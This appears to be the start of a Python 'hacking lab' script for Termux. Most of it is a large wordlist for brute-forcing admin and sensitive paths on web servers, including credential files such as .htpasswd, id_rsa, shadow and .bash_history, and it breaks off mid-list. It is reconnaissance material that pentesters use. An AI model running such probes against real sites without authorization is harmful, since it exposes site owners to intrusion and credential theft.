#!/usr/bin/env python3
# ============================================================
#   DNH HACKING LAB  •  Termux Matrix Edition  •  v3.7
#   Green Matrix Theme  •  Non-Root  •  Single File
#   For your own labs / scoped targets only.
# ============================================================
import os, sys, time, socket, shutil, subprocess, threading, random, warnings, json, re
import concurrent.futures
from datetime import datetime
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, urlunparse

try:
    import requests
    from bs4 import BeautifulSoup
    from colorama import Fore, Style, init
    init(autoreset=True)
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
except ImportError:
    os.system("pip install requests colorama beautifulsoup4 -q")
    import requests
    from bs4 import BeautifulSoup
    from colorama import Fore, Style, init
    init(autoreset=True)
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry

import urllib3
urllib3.disable_warnings()
warnings.filterwarnings("ignore")

# ---------- Matrix GREEN palette ----------
G  = Fore.GREEN
BG = Fore.LIGHTGREEN_EX
C  = Fore.CYAN
Y  = Fore.YELLOW
R  = Fore.RED
W  = Fore.WHITE
B  = Style.BRIGHT
D  = Style.RESET_ALL

# ============================================================
#   ADMIN PATHS  •  ADD YOUR PATHS HERE
# ============================================================
ADMIN_PATHS = [
'@','0','00','01','02','03','04','05','06','07','08','09','1','10','100','1000','1001','101','102','103','11','12','123','13','14','15','1990','1991','1992','1993','1994','1995','1996','1997','1998','1999','1x1','2','20','200','2000','2001','2002','2003','2004','2005','2006','2007','2008','2009','2010','2011','2012','2013','2014','21','22','2257','23','24','25','2g','3','30','300','32','3g','3rdparty','4','400','401','403','404','42','5','50','500','51','6','64','7','7z','8','9','96','a','A','aa','aaa','abc','abc123','abcd','abcd1234','about','About','aboutus','about_us','about-us','AboutUs','abstract','abuse','ac','academic','academics','acatalog','acc','access','access.1','access_db','accessgranted','accessibility','access_log','access-log','access_log.1','access-log.1','accessories','accommodation','account','accountants','account_edit','account_history','accounting','accounts','accountsettings','acct_login','achitecture','acp','act','action','actions','activate','active','activeCollab','activex','activities','activity','ad','adaptive','adclick','add','add_cart','addfav','addnews','addons','addpost','addreply','address','addressbook','address_book','addresses','addtocart','ad_js','adlog','adlogger','adm','~adm','_adm','ADM','admin','~admin','_admin','admin_','Admin','ADMIN','admin1','admin2','admin3','admin4_account','admin4_colon','admin-admin','admin_area','admin_banner','admin_c','admin.cgi','admin-console','admincontrol','admincp','adminhelp','admin_index','admin_interface','admin-interface','administer','administr8','administracion','administrador','administrat','administratie','administration','Administration','administrator','~administrator','administratoraccounts','administrators','administrivia','adminlogin','admin_login','adminlogon','admin_logon','adminpanel','admin.php','admin.pl','adminpro','admins','AdminService','adminsessions','adminsql','admintools','AdminTools','admissions','admon','ADMON','adobe','adodb','ads','adserver','adsl','adv','advanced','advancedsearch','advanced_search','adv_counter','advert','advertise','advertisement','advertisers','advertising','adverts','advice','adview','advisories','af','aff','affiche','affiliate','affiliate_info','affiliates','affiliate_terms','affiliatewiz','africa','agb','agency','agenda','agent','agents','aggregator','AggreSpy','ajax','_ajax','ajax_cron','akamai','akeeba.backend.log','alarm','alarms','album','albums','alcatel','alert','alerts','alias','aliases','all','alltime','all-wcprops','alpha','alt','alumni','alumni_add','alumni_details','alumni_info','alumni_reunions','alumni_update','am','amanda','~amanda','amazon','amember','analog','analyse','analysis','analytics','and','android','announce','announcement','announcements','annuaire','annual','anon','anon_ftp','anonymous','ansi','answer','answers','antibot_image','antispam','antivirus','anuncios','any','aol','ap','apac','apache','~apache','apanel','apc','apexec','api','apis','apl','apm','app','app_browser','app_browsers','app_code','app_data','appeal','appeals','append','appl','apple','applet','applets','appliance','appliation','application','applications','application.wadl','apply','apps','AppsLocalLogin','AppsLogin','app_themes','apr','ar','arbeit','arcade','arch','architect','architecture','archiv','archive','_archive','Archive','archives','archivos','arquivos','array','arrow','ars','art','article','articles','Articles','artikel','artists','arts','artwork','as','ascii','asdf','ashley','asia','ask','askapache','ask_a_question','asmx','asp','aspadmin','aspdnsfcommon','aspdnsfencrypt','aspdnsfgateways','aspdnsfpatterns','aspnet_client','asps','aspx','asset','assetmanage','assetmanagement','assets','_assets','at','AT-admin.cgi','atom','attach','attachment','attachments','attach_mod','attachs','attic','au','auction','auctions','audio','audit','audits','auth','authentication','author','authoring','authorization','authorized_keys','authors','authuser','authusers','auto','autobackup','autocheck','autodeploy','autodiscover','autologin','automatic','automation','automotive','aux','av','avatar','avatars','aw','award','awardingbodies','awards','awl','awmdata','awstats','awstats.conf','axis','axis2','axis2-admin','axis-admin','axs','az','b','B','b1','b2b','b2c','back','backdoor','backend','background','backgrounds','backoffice','BackOffice','backup','_backup','back-up','backup2','backup-db','backup_migrate','backups','bad_link','bak','_baks','bakup','bak-up','balance','balances','ban','bandwidth','bank','banking','banks','banned','banner','banner2','banneradmin','bannerads','banner_element','banners','bar','base','Base','baseball','bash','.bash_history','.bashrc','basic','basket','basketball','baskets','bass','bat','batch','baz','bb','bbadmin','bbclone','bb-hist','bb-histlog','bboard','bbs','bc','bd','bdata','be','bea','bean','beans','beehive','beheer','benefits','benutzer','best','beta','bfc','bg','big','bigadmin','bigip','bilder','bill','billing','bin','~bin','binaries','binary','bins','bio','bios','bitrix','biz','bk','bkup','bl','black','blah','blank','blb','block','blocked','blocks','blog','Blog','blog_ajax','blogger','bloggers','blogindex','blog_inlinemod','blog_report','blogs','blog_search','blogspot','blog_usercp','blow','blue','bm','bmz_cache','bnnr','bo','board','boards','bob','body','bofh','boiler','boilerplate','bonus','bonuses','book','booker','booking','bookmark','bookmarks','books','Books','bookstore','boost_stats','boot','_borders','bot','bots','bottom','bot-trap','boutique','box','boxes','br','brand','brands','broadband','brochure','brochures','broken','broken_link','broker','browse','browser','Browser','bs','bsd','bt','bug','bugs','build','BUILD','builder','buildr','bulk','bulksms','bullet','busca','buscador','buscar','business','Business','button','buttons','buy','buynow','buyproduct','bypass','bz2','c','C','ca','cabinet','cache','_cache','.cache','cachemgr','cachemgr.cgi','caching','cad','cadmins','cal','calc','calendar','calendarevents','calendar_events','calendars','calendar_sports','calender','call','callback','callee','caller','callin','calling','callout','cam','camel','campaign','campaigns','can','canada','captcha','car','carbuyaction','card','cardinal','cardinalauth','cardinalform','cards','career','careers','carp','carpet','cars','cart','carthandler','carts','cas','cases','casestudies','cash','cat','catalog','catalogs','_catalogs','catalogsearch','catalogue','catalog.wci','catalyst','catch','categoria','categories','category','catinfo','cats','cb','cc','ccbill','ccount','ccp14admin','ccs','cd','cdrom','centres','cert','certenroll','certificate','certificates','certification','certified','certs','certserver','certsrv','cf','cfc','cfcache','cfdocs','cfg','cfide','cfm','cfusion','cgi','cgibin','cgi_bin','cgi-bin','cgi-bin/','cgi-bin2','cgi-data','cgi-exe','cgi-home','cgi-image','cgi-local','cgi-perl','cgi-pub','cgis','cgi-script','cgi-shl','cgi-sys','cgi-web','cgi-win','cgiwrap','cgm-web','ch','chan','change','changed','changelog','ChangeLog','changepassword','change_password','changepw','changepwd','changes','channel','charge','charges','chart','charts','chat','chats','check','checking','checkout','checkoutanon','checkout_iclear','checkoutreview','checkpoint','checks','child','children','china','chk','choosing','chpasswd','chpwd','chris','chrome','cinema','cisco','cisweb','cities','citrix','city','ck','ckeditor','ckfinder','cl','claim','claims','class','classes','classic','classified','classifieds','classroompages','cleanup','clear','clearcookies','clearpixel','click','clickheat','clickout','clicks','client','clientaccesspolicy','clientapi','clientes','clients','clientscript','clipart','clips','clk','clock','close','closed','closing','club','cluster','clusters','cm','cmd','cmpi_popup','cms','CMS','cmsadmin','cn','cnf','cnstats','cnt','co','cocoon','code','_code','codec','codecs','codepages','codes','coffee','cognos','coke','coldfusion','collapse','collection','college','columnists','columns','com','com1','com2','com3','comics','comm','command','comment','commentary','commented','comment-page','comment-page-1','comments','commerce','commercial','common','_common','commoncontrols','commun','communication','communications','communicator','communities','community','comp','compact','companies','company','compare','compare_product','comparison','comparison_list','compat','compiled','complaint','complaints','compliance','component','components','compose','composer','compress','compressed','computer','computers','Computers','computing','com_sun_web_ui','comunicator','con','concrete','conditions','conf','_conf','conference','conferences','config','_config','.config','config.local','configs','configuration','configure','confirm','confirmed','conlib','conn','connect','connections','connector','connectors','console','constant','constants','consulting','consumer','cont','contact','Contact','contact_bean','contact-form','contactinfo','contacto','contacts','contactus','contact_us','contact-us','ContactUs','contao','contato','contenido','content','Content','contents','contest','contests','contract','contracts','contrib','contribute','contributor','control','controller','controllers','controlpanel','controls','converge_local','converse','cookie','cookies','cookie_usage','cool','copies','copy','copyright','copyright-policy','corba','core','coreg','corp','corpo','corporate','corporation','corrections','count','counter','counters','country','counts','coupon','coupons','coupons1','course','courses','cover','covers','cp','cpadmin','CPAN','cpanel','cPanel','cpanel_file','cpath','cpp','cps','cpstyles','cpw','cr','crack','crash','crashes','create','createaccount','create_account','createbutton','creation','Creatives','creator','credit','creditcards','credits','crime','crm','crms','cron','cronjobs','crons','crontab','crontabs','crossdomain','crossdomain.xml','crs','crtr','crypt','crypto','cs','cse','csproj','css','_css','csv','ct','ctl','culture','currency','current','custom','customavatars','customcode','customer','customer_login','customers','customgroupicons','customize','custom_log','custom-log','cute','cutesoft_client','cv','cvs','.cvs','CVS','CVS/Entries','.cvsignore','CVS/Repository','CVS/Root','cxf','cy','CYBERDOCS','CYBERDOCS25','CYBERDOCS31','cyberworld','cycle_image','cz','czcmdcvt','d','D','da','daemon','daily','dan','dana-na','dark','dashboard','dat','data','_data','database','_database','database_administration','Database_Administration','databases','datafiles','datas','date','daten','datenschutz','dating','dav','day','db','DB','dba','dbadmin','dbase','_db_backups','dbboon','db_connect','dbg','dbi','dblclk','dbm','dbman','dbmodules','dbms','dbutil','dc','dcforum','dclk','de','deal','dealer','dealers','deals','debian','debug','dec','decl','declaration','declarations','decode','decoder','decrypt','decrypted','decryption','de_DE','def','default','Default','default_icon','default_image','default_logo','default_page','default_pages','defaults','definition','definitions','del','delete','deleted','deleteme','deletion','delicious','demo','demo2','demos','denied','deny','departments','deploy','deployment','_derived','descargas','design','designs','desktop','desktopmodules','desktops','destinations','detail','details','deutsch','dev','_dev','dev2','dev60cgi','devel','develop','developement','developer','developers','development','development.log','device','devices','devs','devtools','df','dh_','dh_phpmyadmin','di','diag','diagnostics','dial','dialog','dialogs','diary','dictionary','diff','diffs','dig','digest','digg','digital','dir','dirb','dirbmark','direct','directadmin','directions','directories','directorio','directory','dir-login','dir-prop-base','dirs','disabled','disallow','disclaimer','disclosure','discootra','discount','discovery','discus','discuss','discussion','disdls','disk','dispatch','dispatcher','display','display_vvcodes','dist','divider','django','dk','dl','dll','dm','dm-config','dmdocuments','dms','DMSDump','dns','do','doc','docebo','docedit','dock','docnote','docroot','docs','docs41','docs51','document','documentation','document_library','documents','Documents and Settings','doinfo','doit','dokuwiki','dologin','domain','domains','donate','donations','done','dot','double','doubleclick','down','download','Download','downloader','download_private','downloads','Downloads','downsys','draft','drafts','dragon','draver','driver','drivers','drop','dropped','drupal','ds','dummy','_dummy','dump','dumpenv','dumps','dumpuser','dvd','dwr','dyn','dynamic','dyop_addtocart','dyop_delete','dyop_quan','e','E','e107_admin','e107_files','e107_handlers','e2fs','ear','easy','ebay','eblast','ebook','ebooks','ebriefs','ec','ecard','ecards','echannel','ecommerce','ecrire','edge','edgy','edit','editaddress','edit_link','editor','editorial','editorials','editors','editpost','edit_profile','edits','edp','edu','education','Education','ee','effort','efforts','egress','ehdaa','ejb','el','electronics','element','elements','elmar','em','email','e-mail','email-addresses','emailafriend','email-a-friend','emailer','emailhandler','emailing','emailproduct','emails','emailsignup','emailtemplates','embed','embedd','embedded','emea','emergency','emoticons','employee','employees','employers','employment','empty','emu','emulator','en','enable-cookies','enc','encode','encoder','encrypt','encrypted','encryption','encyption','end','enduser','endusers','energy','enews','eng','engine','engines','english','English','enterprise','entertainment','Entertainment','entries','Entries','entropybanner','entry','en_us','en_US','env','environ','environment','ep','eproducts','equipment','eric','err','erraddsave','errata','error','error404','errordocs','error_docs','error-espanol','error_log','error-log','error_message','errorpage','errorpages','error_pages','errors','erros','es','esale','esales','es_ES','eshop','esp','espanol','established','estilos','estore','e-store','esupport','et','etc','ethics','eu','europe','evb','event','events','Events','evil','evt','ewebeditor','ews','ex','example','examples','excalibur','excel','exception_log','exch','exchange','exchweb','exclude','exe','exec','executable','executables','exiar','exit','expert','experts','exploits','explore','explorer','export','exports','ext','ext2','extension','extensions','extern','external','externalid','externalisation','externalization','extra','extranet','Extranet','extras','ez','ezshopper','ezsqliteadmin','f','F','fa','fabric','face','facebook','faces','facts','faculty','fail','failed','failure','fake','family','fancybox','faq','FAQ','faqs','fashion','favicon.ico','favorite','favorites','fb','fbook','fc','fcategory','fcgi','fcgi-bin','fck','fckeditor','FCKeditor','fdcp','feature','featured','features','fedora','feed','feedback','feedback_js','feeds','felix','fetch','fi','field','fields','file','fileadmin','filelist','filemanager','files','_files','filesystem','fileupload','fileuploads','filez','film','films','filter','finance','financial','find','finger','finishorder','firefox','firewall','firewalls','firmconnect','firms','firmware','first','fixed','fk','fla','flag','flags','flash','_flash','flash-intro','flex','flights','flow','flowplayer','flows','flv','flvideo','flyspray','fm','fn','focus','foia','folder','folder_new','folders','font','fonts','foo','food','football','footer','footers','for','forcedownload','forget','forgot','forgotpassword','forgot_password','forgot-password','forgotten','form','format','formatting','formhandler','formmail','forms','forms1','formsend','formslogin','formupdate','foro','foros','forrest','fortune','forum','forum1','forum2','forumcp','forumdata','forumdisplay','forum_old','forums','forward','.forward','foto','fotos','foundation','_fpclass','fpdb','fpdf','fr','frame','frames','frameset','framework','francais','france','free','freebsd','freeware','french','fr_FR','friend','friends','frm_attach','frob','from','front','frontend','frontpage','fs','fsck','ftp','~ftp','fuck','fuckoff','fuckyou','full','fun','func','funcs','function','functionlude','function.require','functions','fund','funding','funds','furl','fusion','future','fw','fwlink','fx','g','G','ga','gadget','gadgets','gaestebuch','galeria','galerie','galleries','gallery','gallery2','game','gamercard','games','Games','gaming','ganglia','garbage','gate','gateway','gb','gbook','gccallback','gdform','geeklog','gen','general','generateditems','generator','generic','gentoo','geo','geoip','german','geronimo','gest','gestion','gestione','get','getaccess','getconfig','getfile','get_file','get-file','getFile.cfm','getjobid','getout','gettxt','gfen','gfx','gg','gid','gif','gifs','gift','giftcert','giftoptions','giftreg_manage','giftregs','gifts','git','.git/HEAD','gitweb','gl','glance_config','glimpse','global','Global','global.asa','global.asax','globalnav','globals','globes_admin','glossary','go','goaway','gold','golf','gone','goods','goods_script','google','googlebot','google_sitemap','goto','government','gp','gpapp','gpl','gprs','gps','gr','gracias','grafik','grant','granted','grants','graph','graphics','Graphics','green','greybox','grid','group','groupcp','group_inlinemod','groups','groupware','gs','gsm','guess','guest','~guest','guestbook','guests','guest-tracking','gui','guide','guidelines','guides','gump','gv_faq','gv_redeem','gv_send','gwt','gz','h','H','hack','hacker','hacking','hackme','hadoop','handle','handler','handlers','handles','happen','happening','hard','hardcore','hardware','harm','harming','harmony','head','header','header_logo','headers','headlines','health','Health','healthcare','hello','helloworld','help','Help','help_answer','helpdesk','helper','helpers','hi','hidden','hide','high','highslide','hilfe','hipaa','hire','history','.history','hit','hitcount','hits','hold','hole','holiday','holidays','home','Home','homepage','homes','homework','honda','hooks','hop','horde','host','hosted','hosting','host-manager','hosts','hotel','hotels','hour','hourly','house','how','howto','hp','hpwebjetadmin','hr','ht','hta','.hta','.htaccess','htbin','htdig','htdoc','htdocs','htm','html','HTML','htmlarea','htmls','htpasswd','.htpasswd','http','~http','httpd','~httpd','httpdocs','httpd.pid','httpmodules','https','httpuser','hu','human','humans','humor','hyper','i','I','ia','ibm','icat','ico','icon','icons','icq','id','idbc','idea','ideas','identity','idp','id_rsa','id_rsa.pub','ids','ie','if','iframe','iframes','ig','ignore','ignoring','iis','iisadmin','iisadmpwd','iissamples','im','image','Image','imagefolio','imagegallery','imagenes','imagens','images','_images','Images','images01','images1','images2','images3','imanager','img','_img','img2','imgs','immagini','imp','import','important','imports','impressum','in','inbound','inbox','inc','_inc','incl','include','_include','includes','_includes','incoming','incs','incubator','index','Index','index_01','index1','index_1','index2','index_2','index3','index_adm','index_admin','indexes','index_files','index_var_de','industries','industry','indy_admin','Indy_admin','inetpub','inetsrv','inf','info','info.php','information','informer','infos','infraction','ingres','ingress','ini','init','injection','inline','inlinemod','input','inquire','inquiries','inquiry','insert','install','_install','INSTALL_admin','installation','installer','install.mysql','install.pgsql','installwordpress','install-xaff','install-xaom','install-xbench','install-xfcomp','install-xoffers','install-xpconf','install-xrma','install-xsurvey','instance','instructions','insurance','int','intel','intelligence','inter','interactive','interface','interim','intermediate','intern','internal','international','internet','Internet','interview','interviews','intl','intra','intracorp','intranet','intro','introduction','inventory','investors','invitation','invite','invoice','invoices','ioncube','ip','ipc','ipdata','iphone','ipn','ipod','ipp','ips','ips_kernel','ir','iraq','irc','irc-macadmin','is','isapi','is-bin','iso','isp','issue','issues','it','ita','item','items','it_IT','iw','j','J','j2ee','j2me','ja','jacob','ja_JP','jakarta','japan','jar','java','Java','javac','javadoc','java-plugin','javascript','javascripts','java-sys','javax','jboss','jbossas','jbossws','jdbc','jdk','jennifer','jessica','jexr','jhtml','jigsaw','jira','jj','jmx-console','JMXSoapAdapter','job','jobs','joe','john','join','joinrequests','joomla','journal','journals','jp','jpa','jpegimage','jpg','jquery','jre','jrun','js','_js','jscript','jscripts','jsession','jsf','jsFiles','js-lib','json','json-api','jsp','jsp2','jsp-examples','jsps','jsr','jsso','jsx','jump','juniper','junk','jvm','k','katalog','kb','kboard','kb_results','kcaptcha','keep','kept','kernel','key','keygen','keys','keyword','keywords','kids','kill','kiosk','known_hosts','ko','ko_KR','kontakt','konto-eroeffnen','kr','kunden','l','L','la','lab','labels','labs','landing','landingpages','landwind','lang','lang-en','lang-fr','langs','language','languages','laptops','large','lastnews','lastpost','lat_account','lat_driver','latest','lat_getlinking','lat_signin','lat_signout','lat_signup','launch','launcher','launchpage','law','layout','layouts','_layouts','ldap','leader','leaders','leads','learn','learners','learning','left','legacy','legal','Legal','legal-notice','legislation','lenya','lessons','letters','level','lg','lgpl','lib','_lib','librairies','libraries','library','libs','lic','licence','license','LICENSE','license_afl','licenses','licensing','life','lifestyle','lightbox','limit','line','link','linkex','linkmachine','links','Links','links_submit','linktous','link-to-us','linux','Linux','lisence','lisense','list','listadmin','list-create','list-edit','listinfo','listing','.listing','listings','.listings','lists','list-search','listusers','list_users','list-users','listview','list-view','live','livechat','livehelp','livesupport','livezilla','lo','load','loader','loading','loc','local','locale','localstart','location','locations','locator','lock','locked','lockout','lofiversion','log','~log','Log','log4j','log4net','logfile','logfiles','LogFiles','logfileview','logger','logging','login','Login','login1','loginadmin','login_db','loginflat','login-redirect','logins','login_sendpass','login-us','logo','logoff','logon','logos','logo_sysadmin','logout','logs','~logs','Logs','logview','loja','lost','lost+found','lostpassword','Lotus_Domino_Admin','love','low','lp','~lp','lpt1','lpt2','ls','lst','lt','lucene','lunch_menu','lv','m','M','m1','m6','m6_edit_item','m6_invoice','m6_pay','m7','ma','mac','macadmin','macromedia','maestro','magazin','magazine','magazines','magento','magic','magnifier_xml','magpierss','mail','~mail','mailbox','mailer','mailing','mailinglist','mailings','mail_link','maillist','mailman','mail_password','mails','mailtemplates','mailto','main','Main','mainfile','main.mdb','Main_Page','maint','maintainers','mainten','maintenance','makefile','Makefile','mal','mall','mambo','mambots','man','mana','manage','managed','management','manager','manifest','manifest.mf','MANIFEST.MF','mantis','manual','manuallogin','manuals','manufacturer','manufacturers','map','maps','mark','market','marketing','marketplace','markets','master','masterpages','master.passwd','masters','masthead','match','matches','math','matrix','matt','maven','mb','mbo','mbox','mc','mchat','mcp','mdb','mdb-database','me','media','_media','Media','media_center','mediakit','mediaplayer','medias','mediawiki','medium','meetings','mein-konto','mein-merkzettel','mem','member','member2','memberlist','members','Members','membership','_mem_bin','membre','membres','memcached','memcp','memlogin','memo','memory','menu','menus','Menus','merchant','merchant2','message','messageboard','messages','messaging','meta','.meta','metabase','metadata','metaframe','meta-inf','META-INF','meta_login','metatags','meta_tags','mgr','michael','microsoft','midi','migrate','migrated','migration','military','m_images','min','mina','mine','mini','mini_cal','minicart','minimum','mint','minute','mirror','mirrors','misc','Misc','miscellaneous','missing','mission','mix','mk','mkstats','ml','mlist','mm','_mm','mm5','mms','_mmserverscripts','mmwip','mo','mobi','mobil','mobile','mock','mod','modcp','mode','model','models','modelsearch','modem','moderation','moderator','modify','modlogan','mods','module','modules','modulos','mojo','money','monitor','monitoring','monitors','month','monthly','moodle','more','motd','moto1','moto-news','mount','move','moved','movie','movies','moving.page','mozilla','mp','mp3','mp3s','mqseries','mrtg','ms','msadc','msadm','msft','msg','msie','msn','msoffice','mspace','msql','mssql','ms-sql','mstpre','mt','mta','mt-bin','mt-search','mt-static','multi','multimedia','music','Music','mx','my','myaccount','my-account','myadmin','myblog','mycalendar','mycgi','my-components','myfaces','_mygallery','my-gift-registry','myhomework','myicons','mypage','myphpnuke','myspace','mysql','my-sql','mysqld','mysqldumper','.mysql_history','mysqlmanager','mytag_js','mytp','my-wishlist','n','N','nachrichten','nagios','name','names','national','nav','navigation','navsiteadmin','navSiteAdmin','nc','ne','net','_net','netbsd','netcat','nethome','nets','netscape','netstat','netstorage','network','networking','new','newadmin','newattachment','newposts','newreply','news','News','newsadmin','news_insert','newsite','newsletter','newsletters','newsline','newsroom','newssys','newstarter','newthread','newticket','next','nfs','nice','nieuws','ningbar','nk9','nl','no','nobody','~nobody','node','noindex','no-index','nokia','none','note','notes','_notes','notfound','noticias','notification','notifications','notified','notifier','notify','novell','nr','ns','nsf','ntopic','nude','nuke','nul','null','number','nxfeed','nz','o','O','OA','OAErrorDetailPage','OA_HTML','OasDefault','oa_servlets','oauth','obdc','obj','object','objects','obsolete','obsoleted','odbc','ode','oem','of','ofbiz','off','offer','offerdetail','offers','office','Office','offices','offline','ogl','old','_old','oldie','oldsite','old_site','old-site','omited','on','onbound','online','onsite','op','open','open-account','openads','openapp','openbsd','opencart','opendir','openejb','openfile','openjpa','opensearch','opensource','openvpnadmin','openx','opera','operations','operator','~operator','opinion','opinions','opml','opros','opt','option','options','ora','oracle','oradata','order','order-detail','orderdownloads','ordered','orderfinished','order-follow','order_history','order-history','order-opc','order-return','orders','order-slip','orderstatus','order_status','ordertotal','org','organisation','organisations','organizations','orig','original','os','osc','oscommerce','other','others','otrs','out','outcome','outgoing','outils','outline','output','outreach','_overlay','oversikt','overview','owa','owl','owners','ows','ows-bin','p','P','p2p','p7pm','pa','pack','package','packaged','packages','packaging','packed','pad','page','page1','page_1','page2','page_2','pageid','pagenotfound','page-not-found','pager','pages','_pages','Pages','page_sample1','pagination','paid','paiement','pam','panel','panelc','paper','papers','parse','part','partenaires','partner','partners','parts','party','pass','passes','passive','passport','passw','passwd','.passwd','passwor','password','passwords','past','patch','patches','patents','path','pay','payment','payment_gateway','payments','paypal','paypalcancel','paypal_notify','paypalok','pbc_download','pbcs','pbcsad','pbcsi','pbo','pc','pci','pconf','pd','pda','pdf','PDF','pdf-invoice','pdf-order-slip','pdfs','pear','peek','peel','pem','pending','people','People','perf','.perf','performance','perl','perl5','person','personal','personals','pfx','pg','pgadmin','pgp','pgsql','phf','phishing','phone','phones','phorum','photo','photodetails','photogallery','photography','photos','php','PHP','php168','php3','phpadmin','phpads','phpadsnew','phpbb','phpBB','phpbb2','phpBB2','phpbb3','phpBB3','php-bin','php-cgi','phpEventCalendar','phpinfo','phpinfo.php','phpinfos','php.ini','phpldapadmin','phplist','phplive','phpmailer','phpmanual','phpmv2','phpmyadmin','phpMyAdmin','phpmyadmin2','phpMyAdmin2','phpnuke','phppgadmin','phps','phpsitemapng','phpSQLiteAdmin','phpthumb','php_uploads','phtml','pic','pics','picts','picture','picturecomment','picture_library','pictures','pii','ping','pingback','pipe','pipermail','piranha','pivot','piwik','pix','pixel','pixelpost','pkg','pkginfo','pkgs','pl','placeorder','places','plain','plate','platz_login','play','player','players','player.swf','playing','playlist','please','plenty','plesk-stat','pls','plugin','plugins','plus','plx','pm','pma','PMA','pmwiki','pnadodb','png','pntables','pntemp','poc','podcast','podcasting','podcasts','poi','poker','pol','policies','policy','politics','poll','pollbooth','polls','pollvote','pool','pop','pop3','popular','populate','popup','popup_content','popup_cvv','popup_image','popup_info','popup_magnifier','popup_poptions','popups','porn','port','portal','portals','portfolio','portfoliofiles','portlet','portlets','ports','pos','post','postcard','postcards','posted','postgres','postgresql','posthistory','postinfo','posting','postings','postnuke','postpaid','postreview','posts','post_thanks','posttocar','power','power_user','pp','ppc','ppcredir','ppt','pr','pr0n','pre','preferences','preload','premiere','premium','prepaid','prepare','presentation','presentations','preserve','press','Press','presse','pressreleases','press_releases','pressroom','prev','preview','previews','previous','price','pricelist','prices','pricing','print','printable','printarticle','printenv','printer','printers','printmail','print_order','printpdf','printthread','printview','priv','privacy','Privacy','privacypolicy','privacy_policy','privacy-policy','privat','private','_private','private2','privateassets','privatemsg','prive','privmsg','privs','prn','pro','probe','problems','proc','procedures','process','processform','process_order','procure','procurement','prod','prodconf','prodimages','producers','product','product_compare','productdetails','productimage','product_image','product_images','product_info','production','production.log','productquestion','product_reviews','products','Products','products_new','product-sort','productspecs','product_thumb','productupdates','produkte','professor','profil','profile','.profile','profiles','profiling','proftpd','prog','program','Program Files','programming','programs','progress','project','project-admins','projects','Projects','promo','promos','promoted','promotion','promotions','proof','proofs','prop','prop-base','properties','property','props','prot','protect','protected','protection','proto','provider','providers','proxies','proxy','prueba','pruebas','prv','prv_download','ps','psd','psp','psql','pt','pt_BR','ptopic','pub','public','publication','publications','Publications','public_ftp','public_html','publicidad','publish','published','publisher','pubs','pull','purchase','purchases','purchasing','pureadmin','push','put','putty','putty.reg','pw','pw_ajax','pw_api','pw_app','pwd','py','python','q','q1','q2','q3','q4','qa','qinetiq','qotd','qpid','qsc','quarterly','queries','query','question','questions','queue','queues','quick','quickstart','quiz','quote','quotes','r','R','r57','radcontrols','radio','radmind','radmind-1','rail','rails','Rakefile','ramon','random','rank','ranks','rar','rarticles','rate','ratecomment','rateit','ratepic','rates','ratethread','rating','rating0','ratings','rb','rcLogin','rcp','rcs','RCS','rct','rd','rdf','read','reader','readfile','readfolder','real','realaudio','realestate','RealMedia','receipt','receipts','receive','received','recent','recharge','recherche','recipes','recommend','recommends','record','recorded','recorder','records','recoverpassword','recovery','recycle','recycled','Recycled','red','reddit','redesign','redir','redirect','redirection','redirector','redirects','redis','ref','refer','reference','references','referer','referral','referrers','refuse','refused','reg','reginternal','region','regional','register','registered','registration','registrations','registro','reklama','related','release','releases','religion','remind','reminder','remind_password','remote','remotetracer','removal','removals','remove','removed','render','rendered','reorder','rep','repl','replica','replicas','replicate','replicated','replication','replicator','reply','repo','report','reporting','reports','_reports','reports list','repository','repost','reprints','reputation','req','reqs','request','requested','requests','require','requisite','requisition','requisitions','res','_res','research','Research','reseller','resellers','reservation','reservations','resin','resin-admin','resize','resolution','resolve','resolved','resource','resources','_resources','Resources','respond','responder','rest','restaurants','restore','restored','restricted','result','results','resume','resumes','retail','returns','reusablecontent','reverse','reversed','revert','reverted','review','reviews','rfid','.rhosts','rhtml','right','ro','roadmap','roam','roaming','robot','robotics','robots','robots.txt','role','roles','roller','room','root','~root','Root','rorentity','rorindex','rortopics','route','router','routes','rpc','rs','rsa','rss','RSS','rss10','rss2','rss20','rssarticle','rssfeed','rsync','rte','rtf','ru','rub','ruby','rule','rules','run','rus','rwservlet','s','S','s1','sa','safe','safety','sale','sales','salesforce','sam','samba','saml','sample','samples','san','sandbox','sav','save','saved','saves','sb','sbin','sc','scan','scanned','scans','scgi-bin','sched','schedule','scheduled','scheduling','schema','schemas','schemes','school','schools','science','scope','scr','scratc','screen','screens','screenshot','screenshots','script','scripte','scriptlet','scriptlets','scriptlibrary','_scriptlibrary','scriptresource','scripts','_scripts','Scripts','sd','sdk','se','search','Search','searchnx','search_result','searchresults','search_results','search-results','searchurl','sec','seccode','second','secondary','secret','secrets','section','sections','secure','secureauth','secured','secureform','secure_login','secureprocess','securimage','security','Security','seed','select','selectaddress','selected','selection','self','sell','sem','seminar','seminars','send','sendform','sendfriend','sendmail','sendmessage','send_order','send-password','sendpm','send_pwd','sendthread','sendto','sendtofriend','send_to_friend','sensepost','sensor','sent','seo','serial','serv','serve','server','Server','ServerAdministrator','server_admin_small','SERVER-INF','server-info','servers','server_stats','server-status','service','servicelist','services','Services','servicio','servicios','servlet','Servlet','servlets','Servlets','servlets-examples','sess','session','sessionid','sessionlist','sessions','set','setcurrency','setlocale','setting','settings','setup','setvatsetting','sex','sf','sg','sh','shadow','shaken','share','shared','shares','shell','.sh_history','shim','ship','shipped','shipping','shipping_help','shippinginfo','shipquote','shit','shockwave','shop','shopadmin','shop_closed','shop_content','shopper','shopping','shoppingcart','shopping_cart','shopping-lists','shops','shops_buyaction','shopstat','shopsys','shoutbox','show','showallsites','showcase','showcat','showcode','showenv','showgroups','showjobs','showkey','showlogin','showmap','showmsg','showpost','show_post','showroom','shows','showthread','show_thread','shtml','si','sid','sign','signature','signaturepics','signed','signer','signin','signing','signoff','signon','signout','signup','sign_up','sign-up','simple','simplelogin','simpleLogin','single','single_pages','sink','site','siteadmin','sitebuilder','sitecore','sitefiles','siteimages','sitemap','site_map','site-map','SiteMap','sitemap.gz','sitemaps','sitemap.xml','sitemgr','sites','Sites','SiteScope','sitesearch','SiteServer','sk','skel','skin','skin1','skin1_original','skins','skip','sl','slabel','slashdot','slides','slideshow','slide_show','slimstat','sling','sm','small','smarty','smb','smblogin','smf','smile','smiles','smileys','smilies','sms','smtp','snippets','snoop','snp','so','soap','soapdocs','SOAPMonitor','soaprouter','social','soft','software','Software','sohoadmin','solaris','sold','solution','solutions','solve','solved','somebody','songs','sony','so